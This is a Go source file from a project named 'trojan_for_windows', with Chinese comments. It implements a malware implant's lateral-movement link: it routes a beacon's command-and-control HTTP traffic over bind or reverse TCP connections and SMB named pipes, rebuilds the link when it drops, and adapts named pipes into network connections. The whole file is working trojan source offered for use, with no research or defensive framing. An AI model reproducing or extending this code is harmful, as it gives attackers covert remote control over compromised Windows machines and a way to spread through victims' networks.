package core

import (
	"context"
	"errors"
	"net"
	"os"
	"sync"
	"time"

	"trojan_for_windows/config"
	lat "trojan_for_windows/core/lateral"
)

var (
	leafLinkMu sync.Mutex
	leafLink   *lat.Link
)

// lateralDialContext 是控制面 HTTP 客户端的 DialContext：横向载荷不直连
// SERVER:PORT，而是打开链路 stream；底层链路按需建立并在断开后重建。
func lateralDialContext(ctx context.Context, network, address string) (net.Conn, error) {
	lk, err := ensureLateralLink()
	if err != nil {
		return nil, err
	}
	return lk.OpenStream(lat.PurposeControl, "")
}

func ensureLateralLink() (*lat.Link, error) {
	leafLinkMu.Lock()
	defer leafLinkMu.Unlock()
	if leafLink != nil {
		return leafLink, nil
	}
	conn, err := dialLateralTransport()
	if err != nil {
		return nil, err
	}
	timeout := config.LATERAL.ConnectTimeout
	if timeout <= 0 {
		timeout = 10
	}
	lk, err := lat.NewClient(conn, lat.Config{
		LinkID: config.LATERAL.LinkID, LinkKey: config.LATERAL.LinkKey,
		Transport: config.LATERAL.Transport, Direction: config.LATERAL.Direction,
		Address: config.LATERAL.Address, BeaconID: CurrentBeaconID(),
		ConnectTimeout: time.Duration(timeout) * time.Second,
	})
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	leafLink = lk
	go func() {
		<-lk.Done()
		leafLinkMu.Lock()
		if leafLink == lk {
			leafLink = nil
		}
		leafLinkMu.Unlock()
	}()
	return lk, nil
}

func dialLateralTransport() (net.Conn, error) {
	switch config.LATERAL.Transport + "/" + config.LATERAL.Direction {
	case "tcp/bind":
		ln, err := net.Listen("tcp", config.LATERAL.Address)
		if err != nil {
			return nil, err
		}
		defer ln.Close()
		if tl, ok := ln.(*net.TCPListener); ok {
			_ = tl.SetDeadline(time.Now().Add(30 * time.Second))
		}
		return ln.Accept()
	case "tcp/reverse":
		return net.DialTimeout("tcp", config.LATERAL.Address, 10*time.Second)
	case "smb/bind":
		return createPipeServer(config.LATERAL.Address)
	case "smb/reverse":
		f, err := os.OpenFile(config.LATERAL.Address, os.O_RDWR, 0)
		if err != nil {
			return nil, err
		}
		return &fileConn{f: f}, nil
	default:
		return nil, errors.New("不支持的横向传输：" + config.LATERAL.Transport + "/" + config.LATERAL.Direction)
	}
}

// fileConn 把 *os.File（命名管道）适配成 net.Conn。
type fileConn struct{ f *os.File }

func (c *fileConn) Read(p []byte) (int, error)  { return c.f.Read(p) }
func (c *fileConn) Write(p []byte) (int, error) { return c.f.Write(p) }
func (c *fileConn) Close() error                { return c.f.Close() }
func (c *fileConn) LocalAddr() net.Addr         { return pipeAddr("lateral-local") }
func (c *fileConn) RemoteAddr() net.Addr        { return pipeAddr("lateral-parent") }
func (c *fileConn) SetDeadline(t time.Time) error      { return nil }
func (c *fileConn) SetReadDeadline(t time.Time) error  { return nil }
func (c *fileConn) SetWriteDeadline(t time.Time) error { return nil }

type pipeAddr string

func (a pipeAddr) Network() string { return "pipe" }
func (a pipeAddr) String() string  { return string(a) }
